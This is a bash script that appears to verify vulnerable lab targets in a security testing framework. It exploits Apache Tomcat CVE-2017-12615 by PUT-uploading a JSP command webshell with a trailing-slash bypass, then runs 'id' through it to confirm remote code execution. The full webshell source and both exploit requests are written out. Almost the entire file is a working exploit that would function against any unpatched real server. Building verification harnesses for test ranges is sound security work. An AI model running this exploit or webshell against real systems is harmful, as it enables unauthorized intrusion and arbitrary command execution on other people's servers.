#!/usr/bin/env bash
#
# Ground-truth verification for the tomcat_cve_2017_12615 native vuln role.
#
# CONVENTION (every deploy_native role ships one of these):
#   Usage:  verify.sh <target_host> [port]
#   Runs the role's ground-truth exploit against a deployed target and greps the
#   response for the vuln's success signal.
#   Exit 0 = exploit reproduced (PASS)   ·   Exit 1 = signal not found (FAIL)
#   Prints one PASS/FAIL summary line (parseable) + evidence.
#
# This vuln: Apache Tomcat 8.5.19 (CVE-2017-12615) — the DefaultServlet is left
# writable (readonly=false), so an HTTP PUT can upload a file. Tomcat refuses to
# write a `.jsp` name, but a TRAILING SLASH on the request path bypasses that
# suffix check, so `PUT /poc.jsp/` lands `poc.jsp` on disk. Jasper then compiles
# and runs it on GET → RCE. Signal: `uid=` (from `id`).
set -uo pipefail

ROLE="tomcat_cve_2017_12615"
HOST="${1:?usage: verify.sh <target_host> [port]}"
PORT="${2:-8080}"
SHELL_NAME="poc-$$.jsp"     # unique per run so repeat verifies don't collide
SIGNAL='uid='

# Minimal JSP command webshell: runs the `cmd` request parameter via /bin/sh and
# streams stdout back.
read -r -d '' JSP <<'EOF'
<%@ page import="java.io.*" %><%
String c = request.getParameter("cmd");
if (c != null) {
  Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",c});
  BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
  String l;
  while ((l = br.readLine()) != null) { out.println(l); }
}
%>
EOF

BASE="http://${HOST}:${PORT}"

# 1) Upload the webshell. The trailing slash on the URL is the CVE bypass.
PUT_CODE="$(curl -s -o /dev/null -w '%{http_code}' --max-time 25 \
  -X PUT --data-binary "$JSP" "${BASE}/${SHELL_NAME}/" 2>/dev/null)"

# 2) Trigger it to run `id`.
OUT="$(curl -s --max-time 25 "${BASE}/${SHELL_NAME}?cmd=id" 2>/dev/null)"

if grep -q "$SIGNAL" <<<"$OUT"; then
  echo "PASS  ${ROLE}  ${HOST}:${PORT}  (PUT ${PUT_CODE}, signal: ${SIGNAL})"
  grep -o 'uid=[^ <]*' <<<"$OUT" | head -1
  exit 0
else
  echo "FAIL  ${ROLE}  ${HOST}:${PORT}  (PUT ${PUT_CODE}, signal '${SIGNAL}' not found)"
  echo "---- response (first 300 chars) ----"
  printf '%s\n' "${OUT:0:300}"
  exit 1
fi
